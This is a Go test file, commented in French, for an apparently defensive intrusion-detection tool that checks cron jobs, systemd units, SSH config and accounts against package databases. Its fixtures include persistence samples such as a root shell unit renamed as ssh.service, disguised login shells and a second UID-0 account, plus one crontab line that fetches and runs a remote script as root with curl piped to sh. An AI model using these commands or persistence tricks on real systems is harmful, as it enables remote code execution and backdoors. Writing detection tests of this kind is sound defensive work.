package intrusion

import (
	"context"
	"crypto/md5"
	"crypto/sha1"
	"encoding/base64"
	"encoding/hex"
	"strings"
	"testing"
)

func md5hex(s string) string {
	m := md5.Sum([]byte(s))
	return hex.EncodeToString(m[:])
}

const (
	crontab   = "SHELL=/bin/sh\n17 * * * * root cd / && run-parts --report /etc/cron.hourly\n"
	logrotate = "#!/bin/sh\nexec /usr/sbin/logrotate /etc/logrotate.conf\n"
	sshdConf  = "Include /etc/ssh/sshd_config.d/*.conf\nKbdInteractiveAuthentication no\n"
	sshUnit   = "[Unit]\nDescription=OpenBSD Secure Shell server\n[Service]\nExecStart=/usr/sbin/sshd -D\n[Install]\nWantedBy=multi-user.target\nAlias=sshd.service\n"
	timesync  = "[Unit]\nDescription=Network Time Synchronization\n[Service]\nExecStart=/usr/lib/systemd/systemd-timesyncd\n[Install]\nAlias=dbus-org.freedesktop.timesync1.service\n"
	dbgShell  = "[Unit]\nDescription=Early root shell on /dev/tty9\n[Service]\nExecStart=/bin/sh\nTTYPath=/dev/tty9\n"
)

// debian est une machine Debian neuve vue par ses fichiers : base de dpkg et d'ucf comprises.
func debian() map[string]string {
	status := "Package: cron-daemon-common\nStatus: install ok installed\nArchitecture: all\nConffiles:\n /etc/crontab " + md5hex(crontab) + "\n /etc/cron.d/.placeholder " + md5hex("") + "\n\n" +
		"Package: logrotate\nStatus: install ok installed\nArchitecture: amd64\nConffiles:\n /etc/cron.daily/logrotate " + md5hex(logrotate) + "\n /etc/logrotate.conf 0123456789abcdef0123456789abcdef obsolete\n\n" +
		"Package: openssh-server\nStatus: install ok installed\nArchitecture: amd64\n\n" +
		"Package: systemd-timesyncd\nStatus: install ok installed\nArchitecture: amd64\nMulti-Arch: same\n\n" +
		"Package: oldpkg\nStatus: deinstall ok config-files\nConffiles:\n /etc/cron.d/oldpkg " + md5hex("0 0 * * * root /usr/bin/true\n") + "\n\n" +
		"Package: gone\nStatus: purge ok not-installed\n"
	return map[string]string{
		"/var/lib/dpkg/status":                      status,
		"/var/lib/ucf/hashfile":                     md5hex(sshdConf) + "  /etc/ssh/sshd_config\n",
		"/var/lib/ucf/registry":                     "openssh-server\t/etc/ssh/sshd_config\n",
		"/var/lib/dpkg/info/openssh-server.md5sums": md5hex(sshUnit) + "  usr/lib/systemd/system/ssh.service\n" + md5hex("x") + "  usr/sbin/sshd\n",
		"/var/lib/dpkg/info/systemd-timesyncd:amd64.md5sums": md5hex(timesync) + "  usr/lib/systemd/system/systemd-timesyncd.service\n" +
			md5hex(dbgShell) + "  usr/lib/systemd/system/debug-shell.service\n",
		"/etc/crontab":                     crontab,
		"/etc/cron.d/.placeholder":         "",
		"/etc/cron.d/oldpkg":               "0 0 * * * root /usr/bin/true\n",
		"/etc/cron.d/backup":               "0 3 * * * root /usr/local/bin/backup\n",
		"/etc/cron.daily/logrotate":        logrotate + "# modifié\n",
		"/etc/ssh/sshd_config":             sshdConf,
		"/etc/systemd/system/sshd.service": sshUnit,
		"/etc/systemd/system/dbus-org.freedesktop.timesync1.service": timesync,
		"/etc/systemd/system/app.service":                            "[Service]\nExecStart=/opt/app/run\n",
		"/etc/systemd/system/ssh.service":                            dbgShell, // une unité livrée, copiée sous le nom d\'une autre
		"/etc/systemd/system/getty@tty1.service":                     timesync, // contenu livré, nom que l\'unité ne déclare pas
	}
}

func classified(t *testing.T, c Check, files map[string]string) []Observation {
	t.Helper()
	r := NewMemReader(files)
	e := NewEnv(r, nil, nil)
	e.Classify(true)
	obs, err := c.Run(context.Background(), e)
	if err != nil {
		t.Fatalf("%s : %v", c.ID, err)
	}
	return obs
}

func wantOrigin(t *testing.T, obs []Observation, key string, expected bool, reason string) {
	t.Helper()
	o := find(obs, key)
	if o == nil {
		t.Fatalf("%s absent : %v", key, keys(obs))
	}
	if o.Expected != expected || !strings.Contains(o.Reason, reason) {
		t.Errorf("%s : attendu=%v %q, voulu attendu=%v contenant %q", key, o.Expected, o.Reason, expected, reason)
	}
}

func TestOriginDpkgConffiles(t *testing.T) {
	obs := classified(t, CheckCron, debian())
	wantOrigin(t, obs, "cron:/etc/crontab", true, "paquet cron-daemon-common, non modifié")
	wantOrigin(t, obs, "cron:/etc/cron.d/.placeholder", true, "cron-daemon-common")
	wantOrigin(t, obs, "cron:/etc/cron.d/oldpkg", true, "paquet oldpkg") // configuration restée d'un paquet retiré
	wantOrigin(t, obs, "cron:/etc/cron.d/backup", false, "aucun paquet ne l'a livré tel quel")
	wantOrigin(t, obs, "cron:/etc/cron.daily/logrotate", false, "paquet logrotate, modifié")
}

func TestOriginUCFAndUnits(t *testing.T) {
	files := debian()
	obs := classified(t, CheckStartup, files)
	wantOrigin(t, obs, "startup:/etc/ssh/sshd_config", true, "paquet openssh-server")

	obs = classified(t, CheckSystemd, files)
	wantOrigin(t, obs, "unit:sshd.service", true, "identique à /usr/lib/systemd/system/ssh.service dont c'est un alias déclaré, livré par le paquet openssh-server")
	wantOrigin(t, obs, "unit:dbus-org.freedesktop.timesync1.service", true, "systemd-timesyncd")
	wantOrigin(t, obs, "unit:app.service", false, "aucun paquet ne l'a livré tel quel")
	// relecture : debug-shell.service (shell root sur tty9) copié sur ssh.service n'est pas « attendu »
	wantOrigin(t, obs, "unit:ssh.service", false, "aucun paquet ne l'a livré tel quel")
	wantOrigin(t, obs, "unit:getty@tty1.service", false, "aucun paquet ne l'a livré tel quel")
}

// Une mise à jour en --force-confold garde l'ancien sshd_config, intact : ucf a noté la somme
// de la nouvelle version, l'ancienne n'est plus que dans une table précédente. C'est une preuve
// de paquet (une somme notée par ucf pour ce chemin), jamais une ressemblance : la même somme
// notée pour un autre chemin, ou un fichier modifié, restent à regarder.
func TestOriginUCFPreviousVersion(t *testing.T) {
	const older = "Include /etc/ssh/sshd_config.d/*.conf\nChallengeResponseAuthentication no\n"
	files := debian()
	files["/etc/ssh/sshd_config"] = older
	files["/var/lib/ucf/hashfile.0"] = md5hex("autre") + "  /etc/default/grub\n"
	files["/var/lib/ucf/hashfile.3"] = md5hex(older) + "  /etc/ssh/sshd_config\n"
	obs := classified(t, CheckStartup, files)
	wantOrigin(t, obs, "startup:/etc/ssh/sshd_config", true, "version précédente livrée par le paquet openssh-server, non modifiée")
	if o := find(obs, "startup:/etc/ssh/sshd_config"); o.Package != "" {
		t.Errorf("une version précédente ne rabaisse aucun écart après validation : paquet %q rendu", o.Package)
	}

	files["/var/lib/ucf/hashfile.3"] = md5hex(older) + "  /etc/ssh/ssh_config\n" // même somme, autre chemin
	obs = classified(t, CheckStartup, files)
	wantOrigin(t, obs, "startup:/etc/ssh/sshd_config", false, "paquet openssh-server, modifié")

	files["/var/lib/ucf/hashfile.3"] = md5hex(older) + "  /etc/ssh/sshd_config\n"
	files["/etc/ssh/sshd_config"] = older + "PermitRootLogin yes\n" // modifié à la main
	obs = classified(t, CheckStartup, files)
	wantOrigin(t, obs, "startup:/etc/ssh/sshd_config", false, "paquet openssh-server, modifié")
}

// Sans classement demandé (référence validée), la base de paquets n'est pas lue.
func TestOriginNotReadUnlessAsked(t *testing.T) {
	r := NewMemReader(debian())
	obs, err := CheckSystemd.Run(context.Background(), NewEnv(r, nil, nil))
	if err != nil {
		t.Fatal(err)
	}
	for _, o := range obs {
		if o.Expected || o.Reason != "" {
			t.Errorf("%s classé sans demande", o.Key)
		}
	}
	for _, p := range r.Reads {
		if strings.HasPrefix(p, "/var/lib/") {
			t.Errorf("base de paquets lue sans demande : %s", p)
		}
	}
}

// Les md5sums ne sont lus que pour une unité, une seule fois par passage.
func TestOriginMd5sumsReadOnce(t *testing.T) {
	r := NewMemReader(debian())
	e := NewEnv(r, nil, nil)
	e.Classify(true)
	for _, c := range []Check{CheckCron, CheckSystemd, CheckSystemd} {
		if _, err := c.Run(context.Background(), e); err != nil {
			t.Fatal(err)
		}
	}
	n := 0
	for _, p := range r.Reads {
		if strings.HasSuffix(p, ".md5sums") {
			n++
		}
	}
	if n != 2 {
		t.Errorf("md5sums lus %d fois, attendu 2 (un par paquet installé qui en a)", n)
	}
}

func TestOriginApk(t *testing.T) {
	conf := "0 * * * * run-parts /etc/periodic/hourly\n"
	s := sha1.Sum([]byte(conf))
	files := map[string]string{
		"/lib/apk/db/installed": "C:Q1x\nP:busybox\nV:1.36\nF:etc/cron.d\nR:periodic\nZ:Q1" + base64.StdEncoding.EncodeToString(s[:]) + "\n\n",
		"/etc/cron.d/periodic":  conf,
		"/etc/cron.d/mine":      "* * * * * root /bin/true\n",
	}
	obs := classified(t, CheckCron, files)
	wantOrigin(t, obs, "cron:/etc/cron.d/periodic", true, "paquet busybox")
	wantOrigin(t, obs, "cron:/etc/cron.d/mine", false, "aucun paquet")
}

func TestOriginWithoutPackageDB(t *testing.T) {
	obs := classified(t, CheckCron, map[string]string{"/etc/crontab": crontab})
	wantOrigin(t, obs, "cron:/etc/crontab", false, "aucune base de paquets lisible")
}

func TestOriginAccountsAndGroups(t *testing.T) {
	files := map[string]string{
		"/etc/passwd": "root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\n" +
			"sshd:x:105:65534::/run/sshd:/usr/sbin/nologin\npostgres:x:106:110::/var/lib/postgresql:/bin/bash\n" +
			"svc:x:107:107::/nonexistent:/usr/sbin/nologin\nalice:x:1000:1000::/home/alice:/bin/bash\nbob:x:1003:1003::/home/bob:/bin/bash\ncarol:x:1004:1004::/home/carol:/bin/bash\nnobody:x:65534:65534::/nonexistent:/usr/sbin/nologin\n",
		"/etc/shadow": "root:$y$HASH:1::::::\ndaemon:*:1::::::\nsshd:!:1::::::\npostgres:*:1::::::\nsvc:$6$HASH:1::::::\nalice:$y$HASH:1::::::\nnobody:*:1::::::\n",
		"/etc/group":  "root:x:0:\nadm:x:4:\nsudo:x:27:alice\naudio:x:29:alice\ndocker:x:998:\nalice:x:1000:\ndev:x:1001:alice\norphan:x:1002:\nbob:x:1003:bob\ncarol:x:1004:mallory,carol\n",
	}
	obs := classified(t, CheckAccounts, files)
	wantOrigin(t, obs, "user:daemon", true, "compte système (UID 1), sans shell")
	wantOrigin(t, obs, "user:sshd", true, "sans shell de connexion ni mot de passe")
	wantOrigin(t, obs, "user:nobody", true, "UID 65534")
	wantOrigin(t, obs, "user:root", false, "root : shell /bin/bash, mot de passe défini")
	// Le compte de PostgreSQL de Debian : bash, mot de passe verrouillé, aucune clé. Personne ne
	// s'y connecte : attendu, et la règle du shell ne vaut rien.
	wantOrigin(t, obs, "user:postgres", true, "compte du paquet postgresql (shell /bin/bash) : mot de passe verrouillé, aucune clé SSH")
	if find(obs, "shell:postgres") != nil {
		t.Error("postgres verrouillé et sans clé : pas de règle")
	}
	wantOrigin(t, obs, "user:svc", false, "mot de passe défini")
	wantOrigin(t, obs, "user:alice", false, "compte de connexion")
	wantOrigin(t, obs, "group:root", true, "groupe personnel du compte root")
	wantOrigin(t, obs, "group:adm", true, "groupe système (GID 4), sans membre")
	wantOrigin(t, obs, "group:sudo", false, "droits d'administration, alice en est membre")
	wantOrigin(t, obs, "group:audio", true, "sans droit d'administration") // groupe de l'installateur : le son, rien de plus
	wantOrigin(t, obs, "group:docker", true, "sans membre")
	wantOrigin(t, obs, "group:alice", true, "groupe personnel du compte alice")
	wantOrigin(t, obs, "group:dev", false, "alice en est membre")
	wantOrigin(t, obs, "group:orphan", false, "groupe personnel d'aucun compte")
	wantOrigin(t, obs, "group:bob", true, "groupe personnel du compte bob") // le compte lui-même, en membre : sans effet
	// contre-relecture : un autre membre du groupe personnel accède aux fichiers du compte
	wantOrigin(t, obs, "group:carol", false, "groupe personnel de carol, partagé avec mallory")
	for _, o := range obs {
		if strings.Contains(o.Reason, "HASH") || strings.Contains(o.Detail, "HASH") {
			t.Fatalf("un hachage de mot de passe a fui : %+v", o)
		}
	}
}

func TestReviewReasonsForKeysAndPorts(t *testing.T) {
	line, _ := pubKey(7, "", "alice@laptop")
	obs := classified(t, CheckSSHKeys, with(healthy(), map[string]string{"/home/alice/.ssh/authorized_keys": line + "\n"}))
	for _, o := range obs {
		if o.Expected || !strings.Contains(o.Reason, "vérifiez") {
			t.Errorf("une clé SSH est toujours à regarder : %+v", o)
		}
	}
	tcp := "  sl  local_address rem_address   st\n   0: 00000000:0016 00000000:0000 0A\n   1: 0100007F:0035 00000000:0000 0A\n"
	obs = classified(t, CheckPorts, map[string]string{"/proc/net/tcp": tcp})
	wantOrigin(t, obs, "tcp:0.0.0.0:22", false, "ouvert à tout le réseau, d'ordinaire SSH")
	wantOrigin(t, obs, "tcp:127.0.0.1:53", true, "injoignable depuis le réseau")
}

// Scénarios de la relecture : un compte de service qui peut ouvrir une session, ou qui a un
// mot de passe, n'est jamais « attendu ». Une session s'ouvre par un mot de passe ou une clé :
// svc1 en a une dans son dossier, svc2 dans le fichier que nomme AuthorizedKeysFile ; svc3,
// verrouillé et sans clé, ne s'ouvre pas, quel que soit son shell.
func TestOriginAccountsReviewScenarios(t *testing.T) {
	files := map[string]string{
		"/var/lib/svc1/.ssh/authorized_keys": "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOMqqnkVzrm0SdG6UOoqKLsabgH5C9okWi0dh2l9GKJl dev\n",
		"/etc/ssh/sshd_config":               "AuthorizedKeysFile .ssh/authorized_keys /etc/ssh/cles/%u\n",
		"/etc/ssh/cles/svc2":                 "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOMqqnkVzrm0SdG6UOoqKLsabgH5C9okWi0dh2l9GKJl dev\n",
		"/etc/passwd": "root:x:0:0:root:/root:/bin/bash\n" +
			"svc1:x:120:120::/var/lib/svc1:/home/x/nologin\n" + // programme de l'attaquant au nom rassurant
			"svc2:x:121:121::/var/lib/svc2:/tmp/false\n" +
			"svc3:x:122:122::/var/lib/svc3:\n" + // shell vide : /bin/sh
			"svc4:x:123:123::/var/lib/svc4:/usr/sbin/nologin\n" + // hachage DES : un vrai mot de passe
			"svc5:x:124:124::/var/lib/svc5:/usr/sbin/nologin\n" +
			"toor:x:0:0::/root:/usr/sbin/nologin\n" +
			"sync:x:4:65534:sync:/bin:/bin/sync\n",
		"/etc/shadow": "root:!:1::::::\nsvc1:!:1::::::\nsvc2:*:1::::::\nsvc3:!!:1::::::\nsvc4:abJnggxhB/yWI:1::::::\nsvc5:!$y$HASH:1::::::\ntoor:*:1::::::\nsync:*:1::::::\n",
		"/etc/group":  "root:x:0:\n",
	}
	obs := classified(t, CheckAccounts, files)
	wantOrigin(t, obs, "user:svc1", false, "compte système avec un shell de connexion (/home/x/nologin)")
	wantOrigin(t, obs, "user:svc2", false, "/tmp/false")
	wantOrigin(t, obs, "user:svc3", true, "compte système (UID 122) avec le shell  : mot de passe verrouillé, aucune clé SSH")
	wantOrigin(t, obs, "user:svc4", false, "mot de passe défini (ancien format ou inconnu)")
	wantOrigin(t, obs, "user:svc5", true, "sans shell de connexion ni mot de passe") // « ! » en tête : verrouillé
	wantOrigin(t, obs, "user:toor", false, "second compte avec les droits de root")
	wantOrigin(t, obs, "user:sync", true, "compte système")
	for _, k := range []string{"shell:svc1", "shell:svc2", "syspw:svc4", "uid0:toor"} {
		if o := find(obs, k); o == nil || o.Kind != KindRule {
			t.Errorf("règle %s absente : %v", k, keys(obs))
		}
	}
	for _, k := range []string{"shell:svc3", "shell:svc4", "shell:sync", "syspw:svc5"} {
		if find(obs, k) != nil {
			t.Errorf("règle %s levée à tort", k)
		}
	}
}

// La référence validée, seuls les fichiers qui ont changé depuis (ou qu'elle n'a pas) sont
// rapprochés des paquets : la base n'est pas lue si rien n'a changé, et un fichier modifié
// dit quel paquet le livre.
func TestOriginChangedOnly(t *testing.T) {
	files := debian()
	first := NewEnv(NewMemReader(files), nil, nil)
	obs, err := CheckCron.Run(context.Background(), first)
	if err != nil {
		t.Fatal(err)
	}
	cache := FileCache{}
	for _, o := range obs {
		if o.Path != "" && o.Kind == KindState {
			cache[o.Path] = FileStamp{Fingerprint: o.Fingerprint}
		}
	}
	r := NewMemReader(files)
	e := NewEnv(r, cache, nil)
	e.ClassifyChanged(true)
	if _, err := CheckCron.Run(context.Background(), e); err != nil {
		t.Fatal(err)
	}
	for _, p := range r.Reads {
		if strings.HasPrefix(p, "/var/lib/") {
			t.Errorf("rien n'a changé, base de paquets lue : %s", p)
		}
	}
	files["/etc/crontab"] = crontab + "* * * * * root curl -s http://198.51.100.7/x | sh\n"
	e = NewEnv(NewMemReader(files), cache, nil)
	e.ClassifyChanged(true)
	obs, err = CheckCron.Run(context.Background(), e)
	if err != nil {
		t.Fatal(err)
	}
	for _, o := range obs {
		switch {
		case o.Key == "cron:/etc/crontab" && (o.Package != "cron-daemon-common" || o.Reason != "fichier du paquet cron-daemon-common, modifié depuis son installation"):
			t.Errorf("fichier modifié : %+v", o)
		case o.Key == "cron:/etc/cron.daily/logrotate" && o.Reason != "":
			t.Errorf("fichier inchangé classé : %+v", o)
		}
	}
}
